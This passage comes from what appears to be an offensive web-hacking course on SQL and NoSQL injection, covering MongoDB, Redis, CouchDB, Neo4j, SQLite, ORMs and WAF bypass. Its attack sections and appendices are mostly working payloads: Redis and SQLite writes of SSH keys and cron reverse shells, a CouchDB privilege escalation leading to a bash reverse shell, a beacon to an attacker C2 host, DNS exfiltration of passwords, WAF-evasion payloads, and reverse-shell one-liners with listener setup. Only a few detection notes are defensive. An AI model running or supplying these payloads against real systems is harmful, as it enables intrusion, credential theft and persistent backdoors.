    Sift->>Sift: eval(attacker JS) → RCE in Node.js
    Sift-->>U: Reverse shell

    Note over U,DB: RCE happens in Node, NOT in MongoDB
```

### CVE-2025-23061 — patch bypass via nesting

```javascript
// Patch for CVE-2024-53900 blocked top-level $where
// CVE-2025-23061 nests under $or:
{
    "$or": [
        {"$where": "process.mainModule.require('child_process').execSync('id')"}
    ]
}
// Patched in Mongoose 8.9.5 (Jan 13, 2025)
```

### Detection in source code review

```javascript
// RED FLAG — user-controlled object reaching populate.match:
await Model.find().populate({ match: req.query.match });        // VULNERABLE
await Model.find().populate({ match: JSON.parse(req.body.filter) }); // VULNERABLE

// Safe pattern:
await Model.find().populate({ match: { status: req.query.status } }); // OK
```

## 4.5 Redis — CONFIG SET, MODULE LOAD, Replication

```mermaid
flowchart TD
    A[Redis access via SSRF/injection] --> B{Auth required?}

    B -->|No auth| C[Full attack surface]
    B -->|AUTH set| D[Need credentials first]

    C --> E1[CONFIG SET + RDB write]
    C --> E2[MODULE LOAD .so]
    C --> E3[Replication-based RCE]
    C --> E4[Lua sandbox escape — RediShell]

    E1 --> F1[Write SSH key to ~/.ssh/]
    E1 --> F2[Write cron to /var/spool/cron]
    E1 --> F3[Write webshell to web root]

    E2 --> F4[Direct command exec via module]

    E3 --> F5[SLAVEOF attacker → load module]

    E4 --> F6[CVE-2025-49844 — CVSS 10.0]

    style F4 fill:#16a34a,color:#fff
    style F6 fill:#dc2626,color:#fff
```

### Classic SSH key write

```bash
redis-cli -h target -p 6379
CONFIG SET dir /root/.ssh/
CONFIG SET dbfilename authorized_keys
SET mykey "\n\nssh-rsa AAAA...attacker@kali\n\n"
SAVE
ssh -i attacker_key root@target
```

### Cron job write

```bash
CONFIG SET dir /var/spool/cron/
CONFIG SET dbfilename root
SET pwn "\n\n*/1 * * * * bash -i >& /dev/tcp/IP/4444 0>&1\n\n"
SAVE
```

### MODULE LOAD (Redis ≥4.0)

```bash
# After pushing compiled .so to target filesystem
MODULE LOAD /tmp/exp.so
system.exec "id"
system.exec "bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'"
```

### Master/slave replication RCE (no disk perms needed)

```bash
# Uses RogueRedis — no filesystem write to Redis data dir required
python3 redis-rogue-server.py --rhost target --rport 6379 \
    --lhost 10.10.14.10 --lport 6379
# Internally: SLAVEOF → attacker sends module as replication payload → MODULE LOAD → exec
```

### RediShell — CVE-2025-49844 (CVSS 10.0)

| Attribute | Detail |
|-----------|--------|
| **Type** | Use-after-free in Lua scripting engine |
| **Lua scripting** | DEFAULT-ENABLED |
| **Existed in source** | ~13 years |
| **CVSS** | 10.0 (maximum) |
| **Affected** | All Redis before 6.2.20, 7.2.11, 7.4.6, 8.0.4, 8.2.2 |
| **Trigger** | Malicious EVAL/EVALSHA Lua script |
| **Impact** | Sandbox escape → reverse shell as redis user |
| **Patched** | October 3, 2025 |
| **Reporters** | Wiz Research (Benny Isaacs, Nir Brakha, Sagi Tzadik) via Pwn2Own Berlin |

## 4.6 Elasticsearch, CouchDB, Neo4j, Cassandra

### Elasticsearch attack surface evolution

```mermaid
flowchart TD
    A[Elasticsearch reachable] --> B{Version?}

    B -->|"1.x (<1.2)"| C[CVE-2014-3120 MVEL RCE]
    B -->|1.3-1.4.2| D[CVE-2015-1427 Groovy sandbox escape]
    B -->|5.x+| E[Painless — hardened sandbox]

    C --> RCE[RCE via Runtime.exec]
    D --> RCE

    E --> F{Pivot to Kibana?}
    F -->|Yes| G[Kibana Node.js prototype pollution RCE]
    F -->|No| H[Data exfil only]

    style RCE fill:#16a34a,color:#fff
    style H fill:#facc15,color:#000
```

> **Modern ES (5.x+):** Painless scripting is heavily sandboxed (allowlist, no reflection, seccomp). High-severity RCE CVEs are now **Kibana** bugs (CVE-2024-37287, CVE-2025-25015 — both prototype pollution, CVSS 9.9).

### CouchDB — CVE-2017-12635 parser differential

```bash
# Erlang vs JavaScript JSON parser: duplicate keys parsed differently
curl -X PUT 'http://target:5984/_users/org.couchdb.user:hacker' \
  -H "Content-Type: application/json" \
  -d '{"type":"user","name":"hacker","roles":["_admin"],"roles":[],"password":"hacker"}'

# Now pivot to RCE via query server config:
curl -X PUT 'http://target:5984/_config/query_servers/cmd' \
  -u hacker:hacker \
  -d '"/bin/bash -c \"bash -i >& /dev/tcp/IP/4444 0>&1\""'
```

### Neo4j — Cypher injection + APOC

```cypher
-- Data exfil
MATCH (n:User) WHERE n.name = 'admin' OR 1=1 RETURN n

-- SSRF via APOC (if loaded)
CALL apoc.load.jsonParams("http://169.254.169.254/latest/meta-data/", {}, "")

-- File read
CALL apoc.load.csv('file:///etc/passwd')

-- Persistence
CALL apoc.periodic.repeat('beacon',
  "CALL apoc.load.jsonParams('http://c2.attacker', {}, '')", 60)
```

### Cassandra — UDF JavaScript (when scripting enabled)

```sql
CREATE OR REPLACE FUNCTION exec(cmd text)
RETURNS NULL ON NULL INPUT RETURNS text LANGUAGE javascript AS '
  var p = java.lang.Runtime.getRuntime().exec(cmd);
  var r = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream()));
  var l, out = ""; while ((l = r.readLine()) !== null) out += l + "\\n"; out;
';
SELECT exec('id') FROM system.local;
```

## 4.7 NoSQL Injection → RCE Decision Flowchart

```mermaid
flowchart TD
    Start([NoSQL Injection Confirmed]) --> DB{Which NoSQL DB?}

    DB -->|MongoDB| M1{JS engine enabled?}
    M1 -->|"Yes (<7.0)"| M2["$where / $function RCE"]
    M1 -->|No| M3{Mongoose app?}
    M3 -->|"Yes (<8.9.5)"| M4[CVE-2024-53900 populate RCE]
    M3 -->|No| M5[Data extraction only → credential pivot]
    M2 --> Shell
    M4 --> Shell

    DB -->|Redis| R1{Authentication?}
    R1 -->|None/cracked| R2{Filesystem writable?}
    R2 -->|Yes| R3[CONFIG SET: SSH key / cron / webshell]
    R2 -->|No| R4{Redis ≥4.0?}
    R4 -->|Yes| R5[MODULE LOAD or replication RCE]
    R4 -->|No| R6{Unpatched Lua?}
    R6 -->|Yes| R7[RediShell CVE-2025-49844]
    R3 & R5 & R7 --> Shell

    DB -->|CouchDB| C1[Parser differential → admin]
    C1 --> C2[query_server config → RCE]
    C2 --> Shell

    DB -->|Elasticsearch| E1{Version?}
    E1 -->|"<1.4.3"| E2[Groovy/MVEL sandbox escape]
    E1 -->|5.x+| E3[Data exfil → pivot to Kibana]
    E2 --> Shell

    DB -->|Neo4j| N1{APOC loaded?}
    N1 -->|Yes| N2[SSRF + file read/write + persistence]
    N1 -->|No| N3[Data exfil only]

    DB -->|Cassandra| CA1{UDF scripting enabled?}
    CA1 -->|Yes| CA2[JavaScript UDF → Runtime.exec]
    CA2 --> Shell

    M5 --> Pivot[Credential Pivot]
    E3 --> Pivot
    N3 --> Pivot
    R1 -->|Locked| Pivot
    CA1 -->|No| Pivot

    Pivot --> PV1[Extract admin credentials from DB]
    PV1 --> PV2[Login to application as admin]
    PV2 --> PV3[Exploit admin functionality]
    PV3 --> Shell

    Shell([Shell Achieved])

    style Shell fill:#dc2626,color:#fff
    style Pivot fill:#facc15,color:#000
    style M4 fill:#7c3aed,color:#fff
```

---

# 📓 MODULE 5 — SQLite & ORM Injection

## 5.1 SQLite: load_extension, ATTACH DATABASE

```mermaid
flowchart TD
    A[SQLite SQLi] --> B{load_extension enabled?}

    B -->|Yes| C[Load .so/.dll → RCE]
    B -->|No| D{Filesystem writable?}

    D -->|Yes + cron access| E[ATTACH DATABASE to cron file]
    D -->|Yes + web root| F[Write polyglot to web root]
    D -->|fileio extension| G[writefile to web root]

    style C fill:#16a34a,color:#fff
    style E fill:#facc15,color:#000
```

### load_extension RCE

```sql
SELECT load_extension('/tmp/evil.so');
SELECT load_extension('/tmp/evil', 'entry_point');
```

### ATTACH DATABASE for cron/SSH persistence

```sql
-- Cron reverse shell
ATTACH DATABASE '/etc/cron.d/pwn' AS pwn;
CREATE TABLE pwn.t (data TEXT);
INSERT INTO pwn.t VALUES (
  char(10) || '* * * * * root bash -i >& /dev/tcp/IP/4242 0>&1' || char(10)
);

-- SSH key persistence
ATTACH DATABASE '/root/.ssh/authorized_keys' AS k;
CREATE TABLE k.t (key TEXT);
INSERT INTO k.t VALUES (char(10) || 'ssh-rsa AAAA... attacker@kali' || char(10));
```

### writefile() (fileio extension)

```sql
SELECT writefile('/var/www/html/shell.ext', 'payload_content_here');
```

## 5.2 ORM Injection

ORMs parameterize by default but break in three ways:

```mermaid
flowchart TD
    A[ORM Injection Vectors] --> B[Raw Query Escape Hatches]
    A --> C[Dynamic Aliasing / Column Names]
    A --> D[Library Bugs]

    B --> B1[".raw_sql(), .execute(), .query()"]
    B --> B2["Developer concatenates user input"]

    C --> C1["User input flows into identifiers"]
    C --> C2["Parameterization doesn't cover identifiers"]

    D --> D1[Django CVE-2024-42005 — JSONField alias]
    D --> D2[Mongoose CVE-2024-53900 — populate match]
    D --> D3[Rails CVE-2023-22794 — comment injection]

    style D fill:#dc2626,color:#fff
```

### Django CVE-2024-42005 — JSONField alias injection

```python
# Vulnerable pattern (pre-patch):
def view(request):
    data = json.loads(request.body)
    return JsonResponse(list(Model.objects.values(*data.keys())))

# Attacker payload:
# {"alias\"); DROP TABLE users--": "x"}
# Django constructs: SELECT ... AS "alias"); DROP TABLE users--"
```

### Rails / ActiveRecord

```ruby
User.where("name = '#{params[:name]}'")       # VULNERABLE — classic SQLi
User.order(params[:sort])                      # VULNERABLE — identifier injection
# Payload: ?sort=(CASE WHEN (1=1) THEN id ELSE pg_sleep(5) END)
```

### Sequelize (Node.js)

```javascript
// Operator injection via [] notation
await User.findOne({ where: { email: req.query.email } });
// Endpoint: /users?email[$gt]=  →  fetches all users
```

## 5.3 GraphQL & JSON Body Injection

```graphql
# Injection via GraphQL variable
query { user(filter: "1=1 UNION SELECT password FROM users--") { id } }
```

```bash
# Force sqlmap to handle JSON body
sqlmap -r request.txt --batch --level=5 --risk=3 -p "json_param"
# Asterisk technique: {"status":"*"} → sqlmap injects at *
```

---

# 🛡️ MODULE 6 — Modern WAF Bypass & Tooling

## 6.1 Whitespace, Comments, Case Manipulation

```mermaid
graph TD
    A[Raw payload blocked] --> B{What does the WAF look for?}

    B -->|UNION SELECT keyword pair| C[Break the pair]
    B -->|Specific keywords| D[Case / inline encoding]
    B -->|Standard whitespace| E[Alternative whitespace]
    B -->|Quote characters| F[Hex / CHAR encoding]

    C --> C1["/*!UNION*/SELECT"]
    C --> C2["UNION%0aSELECT"]

    D --> D1[UnIoN SeLeCt]
    D --> D2["unioN/**/selecT"]

    E --> E1["%09 tab, %0a newline, %a0 non-breaking"]

    F --> F1[0x61646d696e]
    F --> F2["CHAR(97,100,109,105,110)"]

    style C fill:#7c3aed,color:#fff
```

### Key whitespace alternatives

| Hex | Character | Notes |
|-----|-----------|-------|
| `%09` | Horizontal tab | Universal |
| `%0a` | Line feed | Universal |
| `%0c` | Form feed | Often missed by WAFs |
| `%a0` | Non-breaking space | MySQL accepts |
| `/**/` | Comment-as-space | Universal |

### MySQL versioned comments

```sql
/*!50000UNION*/ /*!50000SELECT*/
-- Number = "execute if MySQL version >= X"
-- Lets payloads slip past regex filters expecting plain UNION SELECT
```

## 6.2 Encoding Chains

```mermaid
flowchart LR
    A[Original payload] --> B[URL encode]
    B --> C[Hex encode strings]
    C --> D[Double URL encode]
    D --> E[Apache/Nginx decodes once]
    E --> F[App framework decodes once]
    F --> G[DB sees original payload]

    style G fill:#16a34a,color:#fff
```

### Operator replacement (when = is blocked)

```sql
WHERE id = 1
→ WHERE id LIKE 1          -- no wildcards = same semantics
→ WHERE id BETWEEN 1 AND 1 -- range of one
→ WHERE id IN (1)          -- single-value IN
```

## 6.3 Logic-Operator Time Payloads

> These slip past most WAFs in 2024–2026.

```sql
-- XOR-wrapped sleep (works through FortiWAF in many cases)
0'XOR(if(now()=sysdate(),sleep(6),0))XOR'Z

-- Path-context variant
/en-us/'XOR(SELECT(0)FROM(SELECT(SLEEP(6)))a)XOR'Z

-- BENCHMARK as sleep alternative (when sleep() filtered)
1' AND BENCHMARK(10000000, SHA1('a'))-- -

-- MSSQL
1'; WAITFOR DELAY '0:0:5'-- -
```

## 6.4 sqlmap Tamper Chains

```mermaid
flowchart TD
    A[Default sqlmap blocked] --> B[Identify WAF]
    B --> C{Which WAF?}

    C -->|Cloudflare| CF["between, randomcase, space2comment"]
    C -->|ModSecurity CRS| MS["modsecurityversioned, charunicodeencode, space2morehash"]
    C -->|AWS WAF| AW["charunicodeencode, space2randomblank, unionalltounion"]
    C -->|Imperva| IM["concat2concatws, space2morehash, randomcase"]
    C -->|FortiWAF| FT[ghauri fallback often better]

    style FT fill:#facc15,color:#000
```

### Production sqlmap commands

```bash
# Generic WAF bypass
sqlmap -u TARGET --level=5 --risk=3 \
  --tamper=between,charencode,randomcase,space2comment \
  --random-agent --proxy=http://127.0.0.1:8080

# Time-based only
sqlmap -u TARGET --technique=T --time-sec=5

# Full OS pwn mode
sqlmap -u TARGET --os-shell --batch
```

## 6.5 ghauri & Tool Selection Matrix

```bash
# Install
pip install ghauri

# When sqlmap fails on time-based blind
ghauri -r request.txt --technique=T --time-sec=8 --batch

# Force boolean blind
ghauri -u TARGET --technique=B --batch
```

### Tool selection

| Tool | Best for | Key strength |
|------|----------|--------------|
| **sqlmap** | Default; OS pwn | `--os-shell`, 60+ tamper scripts |
| **ghauri** | sqlmap fails on blind | Better WAF handling |
| **NoSQLMap** | Mongo/Couch/Redis | Auth bypass, operator injection |
| **PowerUpSQL** | MSSQL post-ex | Link crawling, CLR loading |
| **SQLRecon** | .NET MSSQL post-ex | EDR-aware |
| **GraphQLmap** | GraphQL injection | Schema-aware probing |

---

# 📚 MODULE 7 — Real-World Case Studies

```mermaid
graph TD
    A[Real-World Cases] --> B[Pre-Auth Appliance RCE]
    A --> C[Library/ORM RCE]
    A --> D[NoSQL RCE]
    A --> E[Bug Bounty]
    A --> F[APT Initial Access]

    B --> B1[MOVEit CVE-2023-34362]
    B --> B2[FortiWeb CVE-2025-25257]
    B --> B3[FortiClient EMS CVE-2023-48788]

    C --> C1[Django CVE-2024-42005]

    D --> D1[Mongoose CVE-2024-53900]
    D --> D2[RediShell CVE-2025-49844]
    D --> D3[CouchDB CVE-2017-12635]

    E --> E1["Starbucks $4,000"]
    E --> E2["Grab $4,500"]

    F --> F1[Cl0p MOVEit — 2700 orgs]

    style B1 fill:#dc2626,color:#fff
    style D2 fill:#dc2626,color:#fff
```

## 7.1 MOVEit Transfer — CVE-2023-34362

> **Class:** Pre-auth SQLi → ASP.NET webshell → mass data theft
> **Scale:** 2,700+ organizations, ~93.3M individuals' data
> **Actor:** Cl0p / TA505

```mermaid
sequenceDiagram
    participant Att as Cl0p Actor
    participant MIS as moveitisapi.dll
    participant DB as MSSQL / Azure SQL
    participant FS as IIS Webroot

    Att->>MIS: POST with SQLi in header
    MIS->>DB: Concatenated query — auth bypass
    Att->>FS: Drop LEMURLOOT webshell as human2.aspx
    Note over FS: Webshell key in X-siLock-Comment header
    Att->>FS: Encrypted command channel
    FS-->>Att: Mass data exfil → ransom
```

**Lessons:** Pre-auth SQLi in enterprise appliances remains top-tier initial access. Multi-DBMS support widens attack surface.

## 7.2 FortiWeb — CVE-2025-25257

> **Class:** Pre-auth header SQLi → Python `.pth` file write → RCE
> **CVSS:** 9.6 • **Affected:** FortiWeb < 7.6.4

```mermaid
flowchart LR
    A["Authorization: Bearer ATTACKER_SQL"] --> B["/cgi-bin/ml-draw.py"]
    B --> C["snprintf into SQL: SELECT ... WHERE token='%s'"]
    C --> D[SQL Injection executes]
    D --> E["Write Python .pth file into site-packages"]
    E --> F[Python interpreter auto-imports .pth]
    F --> G[RCE as web server user]

    style G fill:#dc2626,color:#fff
```

**Lesson:** Chain principle — SQLi alone doesn't give RCE; the chain is SQLi → file write → Python `.pth` import.

## 7.3 FortiClient EMS — CVE-2023-48788

> **Class:** Unauthenticated SQLi → xp_cmdshell → RCE
> **CVSS:** 9.8

The chain matches Module 3 exactly: stacked-query MSSQL → re-enable xp_cmdshell → PowerShell payload. Mass-exploited by April 2024.

## 7.4 Mongoose CVE-2024-53900 & CVE-2025-23061

> **Class:** Node.js library RCE via `$where` evaluated locally by `sift`
> **Impact:** Any app using `Mongoose.populate({match})` with user input

**Key insight:** RCE happens in Node.js, not in MongoDB. Even hardened MongoDB 7.0+ with `--noscripting` is vulnerable through this library chain.

## 7.5 Django CVE-2024-42005

> **Class:** ORM library SQLi via column-alias injection
> **IBB Bounty:** ~$4,263

Shows that even mature ORMs have SQLi bugs. Aliases are an identifier context separate from value parameterization.

## 7.6 CouchDB CVE-2017-12635

> **Class:** Duplicate-key JSON parser discrepancy → admin priv-esc → RCE

Erlang parser saw first `roles` key (`["_admin"]`), JavaScript validator saw last (`[]`). Same pattern appears in HTTP request smuggling and GraphQL alias attacks.

## 7.7 RediShell CVE-2025-49844

> **Class:** Lua UAF sandbox escape → RCE
> **CVSS:** 10.0

Bug existed ~13 years in default-enabled Lua engine. Reminds that even mature software has critical bugs in default features.

## 7.8 Bug Bounty Disclosures

| Target | Discovery | Payout | Lesson |
|--------|-----------|--------|--------|
| **Starbucks** | Time-based blind → MSSQL → xp_cmdshell | $4,000 | Blind chains to RCE |
| **Grab** | X-Forwarded-For header → MySQL UNION | $4,500 | Always test headers |
| **inDrive** | Cookie parameter → boolean blind | $4,134 | Cookies are under-tested |
| **Razer** | WAF bypass via `/*!50000UNION*/` | $4,000 | Module 6 techniques pay off |

## 7.9 Cl0p APT MFT Campaign Timeline

```mermaid
timeline
    title Cl0p / TA505 MFT Campaign
    Dec 2020 : Accellion FTA exploitation begins
    Jan 2021 : DEWMODE webshell campaign at scale
    Feb 2023 : GoAnywhere MFT CVE-2023-0669 (pre-auth)
    May 2023 : MOVEit Transfer CVE-2023-34362 (pre-auth SQLi)
    Jun 2023 : MOVEit follow-on CVEs (35036, 35708)
    2024-2025 : Continued MFT appliance targeting
```

**Pattern:** Find pre-auth SQLi in file-transfer appliance → chain to webshell → mass exfil → ransom.

### Case study pattern distribution

```mermaid
pie title Real-World Case Study Patterns
    "Pre-auth appliance SQLi" : 30
    "Library/ORM RCE" : 25
    "NoSQL RCE (library + config)" : 20
    "Auth bypass → admin → RCE" : 15
    "Header/cookie injection" : 10
```

---

# APPENDICES

---

## 📎 APPENDIX A — Universal Detection Payloads

### Single-character probes

```sql
'        -- single quote
"        -- double quote
`        -- backtick (MySQL identifier)
\        -- backslash
)        -- close paren
';       -- quote + semicolon
```

### Boolean probes (string context)

```sql
' AND '1'='1       -- true
' AND '1'='2       -- false
' OR '1'='1        -- always-true
admin'-- -         -- auth bypass
```

### Time-based probes

```sql
-- MySQL
' AND SLEEP(5)-- -
' AND BENCHMARK(10000000,SHA1('x'))-- -

-- MSSQL
'; WAITFOR DELAY '0:0:5'-- -

-- SQLite (CPU burn)
' AND 1=(WITH RECURSIVE r(i) AS (SELECT 0 UNION SELECT i+1 FROM r WHERE i<10000000) SELECT count(*) FROM r)--
```

### UNION column discovery

```sql
' ORDER BY 1-- -
' ORDER BY 5-- -       -- bisect until error
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL,NULL-- -
```

---

## 📎 APPENDIX B — Engine-Specific Cheatsheets

### B.1 MySQL / MariaDB

```sql
-- Fingerprinting
SELECT @@version, @@version_compile_os, @@hostname;
SELECT @@datadir, @@plugin_dir, @@secure_file_priv;
SELECT current_user(), database();

-- Privileges
SELECT grantee, privilege_type FROM information_schema.user_privileges;
SHOW GRANTS;

-- Schema enumeration
SELECT schema_name FROM information_schema.schemata;
SELECT table_name FROM information_schema.tables WHERE table_schema NOT IN ('mysql','information_schema','performance_schema','sys');
SELECT column_name FROM information_schema.columns WHERE table_name = 'users';

-- Data extraction
SELECT GROUP_CONCAT(username,':',password SEPARATOR '\n') FROM users;

-- File read
SELECT LOAD_FILE('/etc/passwd');

-- UDF chain
SELECT 0x<HEX> INTO DUMPFILE '/usr/lib/mysql/plugin/evil.so';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'evil.so';
SELECT sys_eval('id');
DROP FUNCTION sys_eval;
```

### B.2 MSSQL / SQL Server

```sql
-- Fingerprinting
SELECT @@VERSION, @@SERVERNAME, SYSTEM_USER, DB_NAME();

-- Privileges
SELECT IS_SRVROLEMEMBER('sysadmin');
SELECT * FROM fn_my_permissions(NULL,'SERVER');

-- Schema enumeration
SELECT name FROM sys.databases;
SELECT name FROM sys.tables;
SELECT name FROM sys.columns WHERE object_id = OBJECT_ID('users');

-- xp_cmdshell
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- Hash capture
EXEC master..xp_dirtree '\\10.10.14.10\share\x';

-- Linked servers
SELECT name FROM sys.servers WHERE is_linked = 1;
EXEC('EXEC xp_cmdshell ''whoami''') AT [SQL02];
```

### B.3 SQLite

```sql
-- Fingerprinting
SELECT sqlite_version();
PRAGMA compile_options;

-- Schema
SELECT name FROM sqlite_master WHERE type='table';
SELECT sql FROM sqlite_master WHERE name='users';

-- Extension loading
SELECT load_extension('/tmp/evil.so');

-- ATTACH file write
ATTACH DATABASE '/etc/cron.d/pwn' AS pwn;
CREATE TABLE pwn.t (data TEXT);
INSERT INTO pwn.t VALUES (char(10) || '* * * * * root bash ...' || char(10));
```

---

## 📎 APPENDIX C — RCE Primitive Quick Reference

```sql
-- MySQL — UDF reverse shell (after loading)
SELECT sys_exec('bash -c "bash -i >& /dev/tcp/IP/4444 0>&1"');

-- MSSQL — xp_cmdshell one-liner
';EXEC sp_configure'show advanced options',1;RECONFIGURE;EXEC sp_configure'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell'whoami'-- -

-- SQLite — load_extension
SELECT load_extension('/tmp/evil.so');
```

### Reverse shell one-liners

```bash
# Bash
bash -i >& /dev/tcp/IP/PORT 0>&1

# Python
python3 -c 'import os,socket,subprocess;s=socket.socket();s.connect(("IP",PORT));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'

# PowerShell (base64-encoded for xp_cmdshell)
powershell -nop -w hidden -enc <BASE64>
```

### Listener setup

```bash
rlwrap nc -nlvp 4444

# Shell upgrade once connected:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z, then:
stty raw -echo; fg
export TERM=xterm
```

---

## 📎 APPENDIX D — WAF Bypass Payload Library

### Per-WAF recipes

| WAF | Tamper Chain | Key Technique |
|-----|-------------|---------------|
| **Cloudflare** | `between,randomcase,space2comment` | Case manipulation, versioned comments |
| **ModSecurity CRS** | `modsecurityversioned,charunicodeencode,space2morehash` | MySQL versioned comments |
| **AWS WAF** | `charunicodeencode,space2randomblank,unionalltounion` | Unicode encoding |
| **Imperva** | `concat2concatws,space2morehash,randomcase` | CONCAT substitution |
| **F5 ASM** | `hexentities,charunicodeencode,equaltolike` | HTML entity encoding |
| **FortiWAF** | Use ghauri instead | XOR-wrapped time payloads |

### SELECT/UNION bypass alternatives

```sql
-- MySQL HANDLER (no SELECT/UNION needed)
'; HANDLER users OPEN; HANDLER users READ FIRST; HANDLER users CLOSE-- -

-- Stacked INSERT returning data
'; UPDATE users SET name=(SELECT password FROM users WHERE id=1) WHERE id=2-- -
```

---

## 📎 APPENDIX E — sqlmap & ghauri Command Reference

### sqlmap essentials

```bash
# Basic detection
sqlmap -u TARGET --batch --dbms=mysql

# From Burp request file
sqlmap -r request.txt --batch --level=5 --risk=3

# JSON body injection
sqlmap -u TARGET --data='{"id":"*"}' -H 'Content-Type: application/json'

# OS shell mode
sqlmap -u TARGET --os-shell --batch

# File read
sqlmap -u TARGET --file-read='/etc/passwd'

# WAF bypass
sqlmap -u TARGET --tamper=between,randomcase,space2comment --random-agent
```

### ghauri essentials

```bash
ghauri -u TARGET --technique=T --time-sec=8 --batch
ghauri -r request.txt --dbs --batch
ghauri -u TARGET --proxy=http://127.0.0.1:8080 --batch
```

---

## 📎 APPENDIX F — OOB Exfiltration Payloads

### Channel selection

| Channel | Reliability | Best for |
|---------|-------------|----------|
| **DNS** | Highest | Through tight firewalls, port 53 almost always allowed |
| **HTTP** | Medium | Easy parsing, often blocked by egress filters |
| **SMB** | Windows only | NetNTLM hash capture |

### MSSQL OOB

```sql
-- DNS exfil
DECLARE @d NVARCHAR(255);
SET @d=(SELECT TOP 1 password FROM users WHERE id=1);
EXEC('xp_dirtree ''\\'+@d+'.attacker.oast.fun\x''');

-- SMB hash capture
EXEC master..xp_dirtree '\\10.10.14.10\share\x';
```

### MySQL OOB (Windows only)

```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT password FROM users LIMIT 1), '.attacker.oast.fun\\x'));
```

### Listeners

```bash
# interactsh (open-source Collaborator alternative)
interactsh-client

# Responder (NetNTLM capture)
sudo responder -I eth0

# Crack captured hashes
hashcat -m 5600 hashes.txt rockyou.txt
```

---

## 📎 APPENDIX G — NoSQL Tool Cheatsheets

### NoSQLMap

```bash
git clone https://github.com/codingo/NoSQLMap
cd NoSQLMap && python3 setup.py install
nosqlmap    # interactive mode
```

### Redis hardening checks

```bash
redis-cli -h target INFO server | grep redis_version
redis-cli -h target CONFIG GET requirepass
redis-cli -h target CONFIG GET protected-mode
```

### MongoDB operator injection payloads

```bash
# Auth bypass — form encoded
curl -d 'username=admin&password[$ne]=x' https://target/login

# Auth bypass — JSON
curl -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":"x"}}' https://target/api/login

# Regex extraction
curl -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$regex":"^a"}}' https://target/api/login
```

---

## 📎 APPENDIX H — Glossary & Acronyms

### Core injection terms

| Term | Definition |
|------|------------|
| **Boolean blind** | Only true/false oracle available |
| **Time-based blind** | Response delay is the only oracle |
| **UNION-based** | Direct data extraction via UNION SELECT |
| **Error-based** | Data revealed via triggered SQL errors |
| **Stacked queries** | Multiple statements separated by `;` |
| **Second-order** | Payload stored in one request, fired in a later sink |
| **OOB** | Out-of-Band exfiltration (DNS, HTTP, SMB) |
| **Operator injection** | NoSQL-specific: injecting query operators like `$ne`, `$gt` |

### Privilege terms

| Term | Engine | Meaning |
|------|--------|---------|
| **sysadmin** | MSSQL | Highest server role |
| **FILE priv** | MySQL | Required for INTO OUTFILE / LOAD_FILE |
| **secure_file_priv** | MySQL | System variable restricting file paths |
| **plugin_dir** | MySQL | Directory for UDF placement |

### Tool names

| Tool | Purpose |
|------|---------|
| **sqlmap** | Universal SQLi automation |
| **ghauri** | Modern sqlmap alternative |
| **NoSQLMap** | MongoDB/Couch/Redis injection |
| **PowerUpSQL** | MSSQL post-exploitation (PowerShell) |
| **SQLRecon** | .NET MSSQL toolkit (EDR-aware) |
| **interactsh** | OOB interaction server |
| **Responder** | NTLM capture |
| **hashcat** | GPU password cracking |

### Acronyms

| Acronym | Full |
|---------|------|
| UDF | User Defined Function |
| CLR | Common Language Runtime |
| OLE | Object Linking and Embedding |
| WAF | Web Application Firewall |
| CRS | Core Rule Set (ModSecurity) |
| SSRF | Server-Side Request Forgery |
| RCE | Remote Code Execution |
| LFI | Local File Inclusion |
| ORM | Object-Relational Mapper |
| APT | Advanced Persistent Threat |
| CVE | Common Vulnerabilities and Exposures |
| CVSS | Common Vulnerability Scoring System |
| KEV | Known Exploited Vulnerabilities (CISA) |

---

**Document Version:** 4.0 • **2026 Edition** • **Web Hacking & Red Teaming Course Series**

